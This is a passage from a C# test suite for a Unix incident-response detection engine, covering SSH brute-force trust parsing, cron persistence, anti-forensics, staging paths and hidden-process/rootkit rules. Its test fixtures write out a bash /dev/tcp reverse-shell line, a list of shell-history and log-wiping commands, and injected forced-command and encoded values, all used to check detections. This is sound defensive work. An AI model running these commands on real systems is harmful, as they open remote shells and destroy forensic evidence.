                // 3. Consumer takes first options= field and decodes %25 only once.
                DateTime t0 = new DateTime(2026, 7, 1, 12, 0, 0, DateTimeKind.Utc);
                Fact dupOpt = CreateFact("k_dup", t0, "UacPersistence", "PersistenceConfigurationObserved",
                    "PersistenceMechanism", "ssh-authorized-key", "User", "alice");
                dupOpt.Details = "mechanism=ssh-authorized-key; options=no-pty; options=command%3D\"/tmp/x\"";
                if (RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("SshKeyDupOpt", dupOpt), true))
                    .Contains("GH-UNIX-SSHKEY-001"))
                    return false;

                Fact dblEncoded = CreateFact("k_dbl", t0, "UacPersistence", "PersistenceConfigurationObserved",
                    "PersistenceMechanism", "ssh-authorized-key", "User", "alice");
                dblEncoded.Details = "mechanism=ssh-authorized-key; options=command%253D\"/tmp/x\"";
                return !RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("SshKeyDblEnc", dblEncoded), true))
                    .Contains("GH-UNIX-SSHKEY-001");
            }
            finally
            {
                TryDeleteDir(dirPlain);
                TryDeleteDir(dirForced);
            }
        }

        private static bool GuidedHunt_unix_auth_trust_parsing_edge_cases_and_webshell_remote_wording()
        {
            DateTime t0 = new DateTime(2026, 7, 2, 10, 0, 0, DateTimeKind.Utc);

            // 1. Unflagged text success with escaped origin%3Dverified in a value -> Medium, NEVER High.
            var textInjected = new List<Fact>();
            for (int i = 0; i < 10; i++)
            {
                Fact f = CreateFact("ti_f_" + i, t0.AddSeconds(i), "UacAuth", "SshLoginFailed",
                    "TargetUser", "alice", "RemoteIP", "198.51.100.210");
                f.Details = "port=22 | source=sshd";
                textInjected.Add(f);
            }
            Fact tiOk = CreateFact("ti_ok", t0.AddSeconds(30), "UacAuth", "SshLoginAccepted",
                "TargetUser", "alice", "RemoteIP", "198.51.100.210");
            tiOk.Details = "note=x%20%7C%20origin%3Dverified | port=22 | source=sshd";
            textInjected.Add(tiOk);
            GuidedHuntResult rTi = GuidedHuntPack.Evaluate(CreateSyntheticCase("AuthTextInj", textInjected.ToArray()), true);
            GuidedHuntRuleMatch mTi = rTi.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-SSHBRUTE-001", StringComparison.Ordinal));
            if (mTi == null || !string.Equals(mTi.Severity, "Medium", StringComparison.Ordinal)) return false;

            // 2. Duplicate origin fields -> unverified (neither trusted nor text-sourced).
            GuidedHuntPack.UacAuthTrustInfo dupOrigin = GuidedHuntPack.ParseUacAuthDetails("origin=verified | origin=verified | source=sshd");
            if (dupOrigin.IsTrusted || dupOrigin.IsTextSourced || !string.Equals(dupOrigin.Origin, "unverified", StringComparison.Ordinal))
                return false;

            // 3. Unknown or empty origin value -> neither trusted nor text-sourced.
            GuidedHuntPack.UacAuthTrustInfo unknownOrigin = GuidedHuntPack.ParseUacAuthDetails("origin=custom-plugin | source=sshd");
            if (!unknownOrigin.HasOrigin || unknownOrigin.IsTrusted || unknownOrigin.IsTextSourced)
                return false;
            GuidedHuntPack.UacAuthTrustInfo emptyOrigin = GuidedHuntPack.ParseUacAuthDetails("origin= | source=sshd");
            if (!emptyOrigin.HasOrigin || emptyOrigin.IsTrusted || emptyOrigin.IsTextSourced)
                return false;

            // 4. %25 decoded only once (origin=%2576erified stays "%76erified", NOT "verified").
            GuidedHuntPack.UacAuthTrustInfo singleDecode = GuidedHuntPack.ParseUacAuthDetails("origin=%2576erified | source=sshd");
            if (singleDecode.IsTrusted || !string.Equals(singleDecode.Origin, "%76erified", StringComparison.Ordinal))
                return false;

            // 5. Each flag on its own (user_suspicious alone, remote_ambiguous alone) invalidates both trusted and text-sourced.
            GuidedHuntPack.UacAuthTrustInfo onlyUserSusp = GuidedHuntPack.ParseUacAuthDetails("origin=verified | user_suspicious=1");
            if (!onlyUserSusp.UserSuspicious || onlyUserSusp.RemoteAmbiguous || onlyUserSusp.IsTrusted || onlyUserSusp.IsTextSourced)
                return false;
            GuidedHuntPack.UacAuthTrustInfo onlyRemoteAmbig = GuidedHuntPack.ParseUacAuthDetails("origin=verified | remote_ambiguous=1");
            if (onlyRemoteAmbig.UserSuspicious || !onlyRemoteAmbig.RemoteAmbiguous || onlyRemoteAmbig.IsTrusted || onlyRemoteAmbig.IsTextSourced)
                return false;
            GuidedHuntPack.UacAuthTrustInfo textRemoteAmbig = GuidedHuntPack.ParseUacAuthDetails("remote_ambiguous=1 | source=sshd");
            if (textRemoteAmbig.IsTrusted || textRemoteAmbig.IsTextSourced)
                return false;

            // 6. Untimed acceptance after 10 timed failures -> NO match; equal timestamps -> NO match.
            var untimedAcc = new List<Fact>();
            for (int i = 0; i < 10; i++)
                untimedAcc.Add(CreateFact("ua_f_" + i, t0.AddSeconds(i), "UacAuth", "SshLoginFailed", "RemoteIP", "198.51.100.211"));
            Fact uaOk = CreateFact("ua_ok", DateTime.MinValue, "UacAuth", "SshLoginAccepted", "RemoteIP", "198.51.100.211");
            uaOk.Details = "origin=verified";
            untimedAcc.Add(uaOk);
            if (RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("AuthUntimedAcc", untimedAcc.ToArray()), true))
                .Contains("GH-UNIX-SSHBRUTE-001"))
                return false;

            // 7. WEBSHELL summary uses "distinct remote(s):" rather than "remote IP(s)" when RemoteName is present.
            Fact webName = CreateFact("web_name", t0, "UacWebServer", "HttpRequestObserved",
                "RemoteName", "proxy.internal.local", "HttpMethod", "GET", "RequestTarget", "/uploads/shell.php", "HttpStatus", "200");
            GuidedHuntResult rWeb = GuidedHuntPack.Evaluate(CreateSyntheticCase("WebRemoteName", webName), true);
            GuidedHuntRuleMatch mWeb = rWeb.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-WEBSHELL-001", StringComparison.Ordinal));
            if (mWeb == null) return false;
            string webSummary = mWeb.Summary ?? "";
            if (webSummary.IndexOf("distinct remote(s):", StringComparison.Ordinal) < 0) return false;
            if (webSummary.IndexOf("remote IP(s)", StringComparison.OrdinalIgnoreCase) >= 0) return false;
            return webSummary.IndexOf("proxy.internal.local", StringComparison.Ordinal) >= 0;
        }

        private static bool GuidedHunt_unix_persist_001_cron_periodic_run_parts_filter()
        {
            DateTime t0 = new DateTime(2026, 7, 3, 10, 0, 0, DateTimeKind.Utc);

            // 1. Debian .placeholder under /etc/cron.{hourly,daily,weekly,monthly} -> NO match.
            Fact placeholder = CreateFact("cp_ph", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "cron-periodic-script", "PersistenceName", ".placeholder",
                "Path", "/etc/cron.daily/.placeholder", "Path", "root/etc/cron.daily/.placeholder",
                "CommandLine", "/etc/cron.daily/.placeholder");
            placeholder.Details = "platform=Unix; mechanism=cron-periodic-script; name=.placeholder; source=root/etc/cron.daily/.placeholder";
            if (RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("CronPlaceholder", placeholder), true))
                .Contains("GH-UNIX-PERSIST-001"))
                return false;

            // 2. /etc/cron.daily/.x even with a reverse-shell body -> NO match (run-parts skips dotfiles).
            Fact dotScript = CreateFact("cp_dotx", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "cron-periodic-script", "PersistenceName", ".x",
                "Path", "/etc/cron.daily/.x", "Path", "root/etc/cron.daily/.x",
                "CommandLine", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1");
            dotScript.Details = "platform=Unix; mechanism=cron-periodic-script; name=.x; source=root/etc/cron.daily/.x";
            if (RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("CronDotX", dotScript), true))
                .Contains("GH-UNIX-PERSIST-001"))
                return false;

            // 3. Name containing '.' (backup.sh): Debian run-parts skips it but RHEL run-parts runs it,
            //    so round 4 still raises the lead (flagged run_parts_debian_skips by the deriver).
            Fact dottedExt = CreateFact("cp_ext", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "cron-periodic-script", "PersistenceName", "backup.sh",
                "Path", "/etc/cron.daily/backup.sh", "Path", "root/etc/cron.daily/backup.sh",
                "CommandLine", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1");
            dottedExt.Details = "platform=Unix; mechanism=cron-periodic-script; name=backup.sh; source=root/etc/cron.daily/backup.sh";
            if (!RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("CronDotExt", dottedExt), true))
                .Contains("GH-UNIX-PERSIST-001"))
                return false;

            return UnixR3_periodic_cron_real_intake();
        }

        private static bool GuidedHunt_unix_antifor_001_history_tamper_requires_modifying_action()
        {
            DateTime t0 = new DateTime(2026, 7, 4, 10, 0, 0, DateTimeKind.Utc);

            // 1. Negatives: linpeas-style find mentioning .bash_history (and rm) must NOT match.
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("find / -name .bash_history -o -name x") != null) return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("find / -name .bash_history -o -name rm -o -name x 2>/dev/null") != null) return false;
            var linpeas = new StringBuilder("find / -type f");
            for (int i = 0; i < 120; i++)
                linpeas.Append(" -o -name item").Append(i.ToString(CultureInfo.InvariantCulture));
            linpeas.Append(" -o -name .bash_history -o -name rm 2>/dev/null");
            if (GuidedHuntPack.MatchSuspiciousUnixCommand(linpeas.ToString()) != null) return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("export HISTCONTROL=ignorespace") != null) return false;

            Fact findFact = CreateFact("af_find", t0, "UacAudit", "ProcessExecutionObserved",
                "User", "alice", "CommandLine", "find / -name .bash_history -o -name x 2>/dev/null");
            Fact hcOnly = CreateFact("af_hc_only", t0.AddSeconds(1), "UacShellHistory", "ShellCommandRecorded",
                "User", "alice", "CommandLine", "export HISTCONTROL=ignorespace");
            if (RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("AntiForNegFind", findFact, hcOnly), true))
                .Contains("GH-UNIX-ANTIFOR-001"))
                return false;

            // 2. Positives: explicit modifying history-tamper commands.
            string[] positives = new string[]
            {
                "rm -f ~/.bash_history",
                "shred -u /root/.bash_history",
                "truncate -s 0 ~/.zsh_history",
                "unlink ~/.bash_history",
                "srm ~/.bash_history",
                "> ~/.bash_history",
                "cat /dev/null > ~/.bash_history",
                "echo '' >> ~/.zsh_history",
                "ln -sf /dev/null ~/.bash_history",
                "ln -s /dev/null /root/.bash_history",
                "unset HISTFILE",
                "HISTFILE=/dev/null",
                "export HISTSIZE=0",
                "HISTFILESIZE=0",
                "history -c",
                "history -w /dev/null",
                "set +o history"
            };
            for (int i = 0; i < positives.Length; i++)
            {
                if (!string.Equals(GuidedHuntPack.MatchSuspiciousUnixCommand(positives[i]), "history-tamper", StringComparison.Ordinal))
                    return false;
            }

            // 3. Rule-level verification for required positives and HISTCONTROL pairing.
            Fact rmFact = CreateFact("af_rm", t0, "UacShellHistory", "ShellCommandRecorded", "CommandLine", "rm -f ~/.bash_history");
            Fact lnFact = CreateFact("af_ln", t0.AddSeconds(1), "UacShellHistory", "ShellCommandRecorded", "CommandLine", "ln -sf /dev/null ~/.bash_history");
            Fact unsetFact = CreateFact("af_unset", t0.AddSeconds(2), "UacShellHistory", "ShellCommandRecorded", "CommandLine", "unset HISTFILE");
            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("AntiForPosMod", rmFact, lnFact, unsetFact), true);
            GuidedHuntRuleMatch mPos = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ANTIFOR-001", StringComparison.Ordinal));
            if (mPos == null || !string.Equals(mPos.Severity, "High", StringComparison.Ordinal)) return false;

            Fact hcPaired1 = CreateFact("af_hcp1", t0, "UacShellHistory", "ShellCommandRecorded", "CommandLine", "export HISTCONTROL=ignorespace");
            Fact hcPaired2 = CreateFact("af_hcp2", t0.AddSeconds(1), "UacAudit", "ProcessExecutionObserved", "CommandLine", "journalctl --vacuum-time=1s");
            GuidedHuntResult rPair = GuidedHuntPack.Evaluate(CreateSyntheticCase("AntiForHcPair", hcPaired1, hcPaired2), true);
            GuidedHuntRuleMatch mPair = rPair.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ANTIFOR-001", StringComparison.Ordinal));
            return mPair != null && string.Equals(mPair.Severity, "High", StringComparison.Ordinal);
        }

        private static bool GuidedHunt_unix_antifor_001_journalctl_low_alone_high_when_paired()
        {
            DateTime t0 = new DateTime(2026, 7, 5, 10, 0, 0, DateTimeKind.Utc);

            Fact rotate = CreateFact("j_rot", t0, "UacAudit", "ProcessExecutionObserved",
                "User", "root", "CommandLine", "journalctl --rotate");
            GuidedHuntResult rRot = GuidedHuntPack.Evaluate(CreateSyntheticCase("JournalRotLow", rotate), true);
            GuidedHuntRuleMatch mRot = rRot.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ANTIFOR-001", StringComparison.Ordinal));
            if (mRot == null || !string.Equals(mRot.Severity, "Low", StringComparison.Ordinal)) return false;

            Fact vacuum = CreateFact("j_vac", t0, "UacAudit", "ProcessExecutionObserved",
                "User", "root", "CommandLine", "journalctl --vacuum-time=7d");
            GuidedHuntResult rVac = GuidedHuntPack.Evaluate(CreateSyntheticCase("JournalVacLow", vacuum), true);
            GuidedHuntRuleMatch mVac = rVac.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ANTIFOR-001", StringComparison.Ordinal));
            if (mVac == null || !string.Equals(mVac.Severity, "Low", StringComparison.Ordinal)) return false;

            // Paired with history-tamper or /var/log/ destruction -> High.
            Fact trunc = CreateFact("j_trunc", t0.AddSeconds(2), "UacAudit", "ProcessExecutionObserved",
                "User", "root", "CommandLine", "truncate -s 0 /var/log/auth.log");
            GuidedHuntResult rHigh = GuidedHuntPack.Evaluate(CreateSyntheticCase("JournalPairedHigh", vacuum, trunc), true);
            GuidedHuntRuleMatch mHigh = rHigh.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ANTIFOR-001", StringComparison.Ordinal));
            return mHigh != null && string.Equals(mHigh.Severity, "High", StringComparison.Ordinal);
        }

        private static bool GuidedHunt_unix_staging_path_excludes_xdg_local_prefixes()
        {
            // XDG standard prefixes must NOT be treated as hidden staging paths.
            if (GuidedHuntPack.IsUnixStagingPath("~/.local/bin/mytool")) return false;
            if (GuidedHuntPack.IsUnixStagingPath("/home/alice/.local/bin/pipx")) return false;
            if (GuidedHuntPack.IsUnixStagingPath("/root/.local/bin/helper")) return false;
            if (GuidedHuntPack.IsUnixStagingPath("~/.local/share/flatpak/exports/bin/app")) return false;
            if (GuidedHuntPack.IsUnixStagingPath("/home/alice/.local/share/flatpak/app/org.example/run")) return false;
            if (GuidedHuntPack.IsUnixStagingDirectory("/home/alice/.local/bin")) return false;
            if (GuidedHuntPack.IsUnixStagingDirectory("/home/alice/.local/share/flatpak")) return false;

            // /tmp, /var/tmp, /dev/shm, non-XDG .local paths, and deeper dot-segments MUST remain staging.
            if (!GuidedHuntPack.IsUnixStagingPath("/tmp/dropper")) return false;
            if (!GuidedHuntPack.IsUnixStagingPath("/var/tmp/stage")) return false;
            if (!GuidedHuntPack.IsUnixStagingPath("/dev/shm/kit/top")) return false;
            if (!GuidedHuntPack.IsUnixStagingPath("/home/alice/.cache/implant")) return false;
            if (!GuidedHuntPack.IsUnixStagingPath("/home/alice/.local/evil")) return false;
            if (!GuidedHuntPack.IsUnixStagingPath("/home/alice/.local/bin/.hidden")) return false;
            if (!GuidedHuntPack.IsUnixStagingPath("/tmp/.local/bin/evil")) return false;
            if (!GuidedHuntPack.IsUnixStagingDirectory("/tmp")) return false;
            if (!GuidedHuntPack.IsUnixStagingDirectory("/dev/shm")) return false;
            return GuidedHuntPack.IsUnixStagingDirectory("/home/alice/.hidden");
        }

        private static bool AnalyzeFolder_uac_process_links_and_hidden_pids_parse_and_caps()
        {
            // 1. Direct parser unit checks: exact sample line, padded columns, target containing " -> ", missing/garbage lines.
            string pid;
            string target;
            bool deleted;

            string sampleExe = "lrwxrwxrwx 1 root                         7823 0 Mar 24 19:38 /proc/977/exe -> /dev/shm/kit/top (deleted)";
            if (!UacProcessLinkDeriver.TryParseProcLinkLine(sampleExe, "exe", out pid, out target, out deleted))
                return false;
            if (pid != "977" || target != "/dev/shm/kit/top" || !deleted) return false;

            string paddedCwd = "lrwxrwxrwx   1   root                         7823   0 Mar 24 19:38 /proc/977/cwd -> /dev/shm/kit";
            if (!UacProcessLinkDeriver.TryParseProcLinkLine(paddedCwd, "cwd", out pid, out target, out deleted))
                return false;
            if (pid != "977" || target != "/dev/shm/kit" || deleted) return false;

            string arrowTarget = "lrwxrwxrwx 1 root root 0 Mar 24 19:38 /proc/555/exe -> /tmp/a -> b (deleted)";
            if (!UacProcessLinkDeriver.TryParseProcLinkLine(arrowTarget, "exe", out pid, out target, out deleted))
                return false;
            if (pid != "555" || target != "/tmp/a -> b" || !deleted) return false;

            // Missing arrow, garbage, and mismatched link type must return false.
            if (UacProcessLinkDeriver.TryParseProcLinkLine("lrwxrwxrwx 1 root root 0 Mar 24 19:38 /proc/977/exe", "exe", out pid, out target, out deleted))
                return false;
            if (UacProcessLinkDeriver.TryParseProcLinkLine("ls: cannot read symbolic link '/proc/1/exe': Permission denied", "exe", out pid, out target, out deleted))
                return false;
            if (UacProcessLinkDeriver.TryParseProcLinkLine(paddedCwd, "exe", out pid, out target, out deleted))
                return false;
            if (!UacProcessLinkDeriver.TryParseHiddenPidLine("  977  ", out pid) || pid != "977")
                return false;
            if (UacProcessLinkDeriver.TryParseHiddenPidLine("not-a-pid", out pid))
                return false;
            if (UacProcessLinkDeriver.TryParseHiddenPidLine("0", out pid))
                return false;

            // 2. End-to-end UAC folder intake + escaping + rule firing + line-length and 50,000-line caps.
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_proclinks_" + Guid.NewGuid().ToString("N"));
            string capDir = Path.Combine(Path.GetTempPath(), "ircol_uac_proccaps_" + Guid.NewGuid().ToString("N"));
            try
            {
                string procDir = Path.Combine(dir, "live_response", "process");
                Directory.CreateDirectory(procDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-03-24 19:38:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-03-24 19:38:00 +0000 INF Operating system: linux\r\n" +
                    "2026-03-24 19:38:00 +0000 INF Hostname: ROOTKIT-HOST\r\n",
                    new UTF8Encoding(false));

                File.WriteAllText(Path.Combine(procDir, "running_processes_full_paths.txt"),
                    sampleExe + "\r\n" +
                    "lrwxrwxrwx 1 root root 0 Mar 24 19:38 /proc/939/exe -> /dev/shm/kit/agent\r\n" +
                    "lrwxrwxrwx 1 root root 0 Mar 24 19:38 /proc/800/exe -> /tmp/weird;deleted=false\x1b[31m\r\n" +
                    "lrwxrwxrwx 1 root root 0 Mar 24 19:38 /proc/100/exe -> /usr/sbin/sshd (deleted)\r\n" +
                    "ls: cannot read symbolic link '/proc/1/exe': Permission denied\r\n",
                    new UTF8Encoding(false));

                File.WriteAllText(Path.Combine(procDir, "ls_-l_proc_pid_cwd.txt"),
                    paddedCwd + "\r\n" +
                    "lrwxrwxrwx 1 root root 0 Mar 24 19:38 /proc/100/cwd -> /\r\n",
                    new UTF8Encoding(false));

                File.WriteAllText(Path.Combine(procDir, "hidden_pids_for_ps_command.txt"),
                    "939\r\n977\r\n43168\r\ngarbage-line\r\n",
                    new UTF8Encoding(false));

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                c.FactStore = FactStore.BuildFromCase(c);

                string linksCsv = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacProcessLinksCsv);
                string hiddenCsv = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacHiddenProcessesCsv);
                if (string.IsNullOrEmpty(linksCsv) || !File.Exists(linksCsv)) return false;
                if (string.IsNullOrEmpty(hiddenCsv) || !File.Exists(hiddenCsv)) return false;

                string evidenceIndex = File.ReadAllText(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacEvidenceIndexCsv));
                if (evidenceIndex.IndexOf("running_processes_full_paths.txt", StringComparison.OrdinalIgnoreCase) < 0 ||
                    evidenceIndex.IndexOf("hidden_pids_for_ps_command.txt", StringComparison.OrdinalIgnoreCase) < 0 ||
                    evidenceIndex.IndexOf("normalized-source", StringComparison.OrdinalIgnoreCase) < 0)
                    return false;

                // Verify control char sanitization and Details separator escaping on PID 800.
                Fact pid800 = c.FactStore.Facts.FirstOrDefault(f =>
                    string.Equals(f.Source, UacProcessLinkNormalizer.SourceName, StringComparison.Ordinal) &&
                    HasEntity(f, "ProcessId", "800"));
                if (pid800 == null) return false;
                if ((pid800.Details ?? "").IndexOf('\x1b') >= 0) return false;
                if ((pid800.Details ?? "").IndexOf("weird%3Bdeleted%3Dfalse", StringComparison.Ordinal) < 0) return false;

                // Verify guided hunt fires PROC-002 (High), PROC-003 (High), and ROOTKIT-001 (High).
                GuidedHuntResult hunt = GuidedHuntPack.Evaluate(c, true);
                GuidedHuntRuleMatch proc2 = hunt.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-PROC-002", StringComparison.Ordinal));
                GuidedHuntRuleMatch proc3 = hunt.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-PROC-003", StringComparison.Ordinal));
                GuidedHuntRuleMatch rootkit = hunt.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ROOTKIT-001", StringComparison.Ordinal));
                if (proc2 == null || !string.Equals(proc2.Severity, "High", StringComparison.Ordinal)) return false;
                if (proc3 == null || !string.Equals(proc3.Severity, "High", StringComparison.Ordinal)) return false;
                if (rootkit == null || !string.Equals(rootkit.Severity, "High", StringComparison.Ordinal)) return false;
                if ((rootkit.Summary ?? "").IndexOf("977 -> \"/dev/shm/kit/top\" (deleted)", StringComparison.Ordinal) < 0) return false;
                if ((rootkit.Summary ?? "").IndexOf("ignored 1 PID(s)", StringComparison.Ordinal) < 0) return false;

                // 3. Caps check: 4,096 char line cap + 50,000 line count cap.
                Directory.CreateDirectory(capDir);
                File.WriteAllText(Path.Combine(capDir, "uac.log"), "UAC version: 3.1.0");
                string capProcDir = Path.Combine(capDir, "live_response", "process");
                Directory.CreateDirectory(capProcDir);
                using (var sw = new StreamWriter(Path.Combine(capProcDir, "running_processes_full_paths.txt"), false, new UTF8Encoding(false)))
                {
                    sw.WriteLine("lrwxrwxrwx 1 root root 0 Mar 24 19:38 /proc/1/exe -> /tmp/" + new string('a', 4200));
                    for (int i = 2; i <= 50005; i++)
                        sw.WriteLine("lrwxrwxrwx 1 root root 0 Mar 24 19:38 /proc/" + i.ToString(CultureInfo.InvariantCulture) + "/exe -> /usr/bin/app");
                }
                var capWarnings = new List<string>();
                UacProcessLinkDeriver.DeriveInto(capDir, capDir, capWarnings);
                string capCsv = Path.Combine(capDir, ArtifactNames.UacProcessLinksCsv);
                if (!File.Exists(capCsv)) return false;
                List<Fact> capFacts = UacProcessLinkNormalizer.ToFacts(capCsv);
                // Line 1 was oversized (skipped); lines 2..50000 = 49,999 valid rows; lines 50001..50005 capped.
                if (capFacts.Count != 49999) return false;
                bool warnedCap = capWarnings.Any(w => w.IndexOf("50000 lines", StringComparison.Ordinal) >= 0);
                bool warnedSkip = capWarnings.Any(w => w.IndexOf("oversized", StringComparison.OrdinalIgnoreCase) >= 0);
                return warnedCap && warnedSkip;
            }
            finally
            {
                TryDeleteDir(dir);
                TryDeleteDir(capDir);
            }
        }

        private static bool GuidedHunt_unix_proc_002_003_and_rootkit_001_rules()
        {
            // 1. GH-UNIX-PROC-002: deleted daemon outside staging -> Low with package-upgrade note; deleted in staging -> High.
            Fact daemonDel = CreateFact("exe_daemon", DateTime.MinValue, "UacProcessLink", "ProcessExeLink",
                "ProcessId", "412", "Path", "/usr/sbin/sshd");
            daemonDel.Details = "pid=412; link_type=exe; target=/usr/sbin/sshd; deleted=true; source=live_response/process/running_processes_full_paths.txt";
            GuidedHuntResult rLow2 = GuidedHuntPack.Evaluate(CreateSyntheticCase("Proc2Low", daemonDel), true);
            GuidedHuntRuleMatch mLow2 = rLow2.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-PROC-002", StringComparison.Ordinal));
            if (mLow2 == null || !string.Equals(mLow2.Severity, "Low", StringComparison.Ordinal)) return false;
            if ((mLow2.Summary ?? "").IndexOf("check for recent package upgrades", StringComparison.OrdinalIgnoreCase) < 0) return false;
            if (!rLow2.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-PROC-002", StringComparison.Ordinal))) return false;

            Fact stagingDel = CreateFact("exe_stage", DateTime.MinValue, "UacProcessLink", "ProcessExeLink",
                "ProcessId", "977", "Path", "/dev/shm/kit/top");
            stagingDel.Details = "pid=977; link_type=exe; target=/dev/shm/kit/top; deleted=true; source=live_response/process/running_processes_full_paths.txt";
            GuidedHuntResult rHigh2 = GuidedHuntPack.Evaluate(CreateSyntheticCase("Proc2High", stagingDel), true);
            GuidedHuntRuleMatch mHigh2 = rHigh2.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-PROC-002", StringComparison.Ordinal));
            if (mHigh2 == null || !string.Equals(mHigh2.Severity, "High", StringComparison.Ordinal)) return false;
            if (!string.Equals(mHigh2.AttackTechniqueId, "T1070.004", StringComparison.Ordinal)) return false;

            // 2. GH-UNIX-PROC-003: staging cwd alone -> Medium; staging cwd + staging/deleted exe same PID -> High; XDG cwd -> no match.
            Fact cwdTmp = CreateFact("cwd_tmp", DateTime.MinValue, "UacProcessLink", "ProcessCwdLink",
                "ProcessId", "501", "Path", "/tmp");
            cwdTmp.Details = "pid=501; link_type=cwd; target=/tmp; deleted=false; source=live_response/process/ls_-l_proc_pid_cwd.txt";
            Fact normalExe = CreateFact("exe_501", DateTime.MinValue, "UacProcessLink", "ProcessExeLink",
                "ProcessId", "501", "Path", "/usr/bin/python3");
            normalExe.Details = "pid=501; link_type=exe; target=/usr/bin/python3; deleted=false; source=live_response/process/running_processes_full_paths.txt";
            GuidedHuntResult rMed3 = GuidedHuntPack.Evaluate(CreateSyntheticCase("Proc3Med", cwdTmp, normalExe), true);
            GuidedHuntRuleMatch mMed3 = rMed3.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-PROC-003", StringComparison.Ordinal));
            if (mMed3 == null || !string.Equals(mMed3.Severity, "Medium", StringComparison.Ordinal)) return false;
            if (!rMed3.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-PROC-003", StringComparison.Ordinal))) return false;

            Fact cwdKit = CreateFact("cwd_kit", DateTime.MinValue, "UacProcessLink", "ProcessCwdLink",
                "ProcessId", "977", "Path", "/dev/shm/kit");
            cwdKit.Details = "pid=977; link_type=cwd; target=/dev/shm/kit; deleted=false; source=live_response/process/ls_-l_proc_pid_cwd.txt";
            GuidedHuntResult rHigh3 = GuidedHuntPack.Evaluate(CreateSyntheticCase("Proc3High", cwdKit, stagingDel), true);
            GuidedHuntRuleMatch mHigh3 = rHigh3.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-PROC-003", StringComparison.Ordinal));
            if (mHigh3 == null || !string.Equals(mHigh3.Severity, "High", StringComparison.Ordinal)) return false;

            Fact cwdXdg = CreateFact("cwd_xdg", DateTime.MinValue, "UacProcessLink", "ProcessCwdLink",
                "ProcessId", "600", "Path", "/home/alice/.local/bin");
            cwdXdg.Details = "pid=600; link_type=cwd; target=/home/alice/.local/bin; deleted=false";
            if (RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("Proc3Xdg", cwdXdg), true)).Contains("GH-UNIX-PROC-003"))
                return false;

            // 3. GH-UNIX-ROOTKIT-001: race-only PID gives NO match; confirmed PID + race PID gives High with T1014/T1564.
            Fact racePid = CreateFact("hid_race", DateTime.MinValue, "UacHiddenProcess", "HiddenProcessObserved",
                "ProcessId", "43168");
            racePid.Details = "pid=43168; has_exe=false; exe_deleted=false";
            if (RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("RootkitRaceOnly", racePid), true))
                .Contains("GH-UNIX-ROOTKIT-001"))
                return false;

            Fact confirmedPid = CreateFact("hid_977", DateTime.MinValue, "UacHiddenProcess", "HiddenProcessObserved",
                "ProcessId", "977", "Path", "/dev/shm/kit/top");
            confirmedPid.Details = "pid=977; has_exe=true; exe_target=/dev/shm/kit/top; exe_deleted=true";
            GuidedHuntResult rRk = GuidedHuntPack.Evaluate(CreateSyntheticCase("RootkitHit", confirmedPid, racePid), true);
            GuidedHuntRuleMatch mRk = rRk.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ROOTKIT-001", StringComparison.Ordinal));
            if (mRk == null || !string.Equals(mRk.Severity, "High", StringComparison.Ordinal)) return false;
            if (!string.Equals(mRk.AttackTechniqueId, "T1014, T1564", StringComparison.Ordinal)) return false;
            if ((mRk.Summary ?? "").IndexOf("977 -> \"/dev/shm/kit/top\" (deleted)", StringComparison.Ordinal) < 0) return false;
            if ((mRk.Summary ?? "").IndexOf("ignored 1 PID(s)", StringComparison.Ordinal) < 0) return false;
            if (!mRk.FactIds.Contains("hid_977") || mRk.FactIds.Contains("hid_race")) return false;
            if (!rRk.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-ROOTKIT-001", StringComparison.Ordinal))) return false;

            // 4. Fallback correlation: unenriched UacHiddenProcess matched via UacProcessLink exe fact.
            Fact fallbackHidden = CreateFact("hid_fb", DateTime.MinValue, "UacHiddenProcess", "HiddenProcessObserved",
                "ProcessId", "977");
            fallbackHidden.Details = "pid=977; has_exe=false; exe_deleted=false; source=live_response/process/hidden_pids_for_ps_command.txt";
